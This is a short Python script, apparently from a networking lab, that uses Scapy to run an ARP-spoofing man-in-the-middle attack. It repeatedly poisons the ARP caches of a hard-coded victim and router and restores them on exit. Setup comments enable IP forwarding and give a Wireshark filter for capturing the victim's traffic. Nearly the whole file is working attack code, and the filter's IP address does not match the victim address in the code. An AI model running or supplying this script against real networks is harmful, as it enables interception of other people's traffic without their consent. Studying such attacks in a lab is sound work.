# arp_spoofing.py
# Run these commands in a terminal before using the script:
#   sudo iptables -P FORWARD ACCEPT
#   sudo sysctl -w net.ipv4.ip_forward=1
#
# In Wireshark, filter traffic from the victim with:
#   ip.src == 192.168.58.129
#
# Clear the ARP/neighbor cache with:
#   sudo ip -s -s neigh flush all

import time

from scapy.all import ARP, send


def vittima_spoof(victim_ip, victim_mac, fake_mac, fake_ip):
    arp_reply = ARP()
    arp_reply.op = 2
    arp_reply.pdst = victim_ip
    arp_reply.hwdst = victim_mac
    arp_reply.hwsrc = fake_mac
    arp_reply.psrc = fake_ip
    send(arp_reply, verbose=False)


def router_spoof(router_ip, router_mac, fake_mac, fake_ip):
    arp_reply = ARP()
    arp_reply.op = 2
    arp_reply.pdst = router_ip
    arp_reply.hwdst = router_mac
    arp_reply.hwsrc = fake_mac
    arp_reply.psrc = fake_ip
    send(arp_reply, verbose=False)


def leaving_quietly(victim_ip, victim_mac, router_ip, router_mac):
    arp_response = ARP()
    arp_response.op = 2
    arp_response.pdst = router_ip
    arp_response.hwdst = router_mac
    arp_response.hwsrc = victim_mac
    arp_response.psrc = victim_ip
    send(arp_response, verbose=False)

    arp_response = ARP()
    arp_response.op = 2
    arp_response.pdst = victim_ip
    arp_response.hwdst = victim_mac
    arp_response.hwsrc = router_mac
    arp_response.psrc = router_ip
    send(arp_response, verbose=False)


if __name__ == "__main__":
    victim_ip = "10.0.2.3"
    victim_mac = "08:00:27:55:44:07"
    router_ip = "10.0.2.1"
    router_mac = "52:54:00:12:35:00"
    attacker_mac = "08:00:27:7e:0b:90"

    try:
        while True:
            vittima_spoof(victim_ip, victim_mac, attacker_mac, router_ip)
            router_spoof(router_ip, router_mac, attacker_mac, victim_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        leaving_quietly(victim_ip, victim_mac, router_ip, router_mac)
        print("Exiting... ARP tables have been restored.")
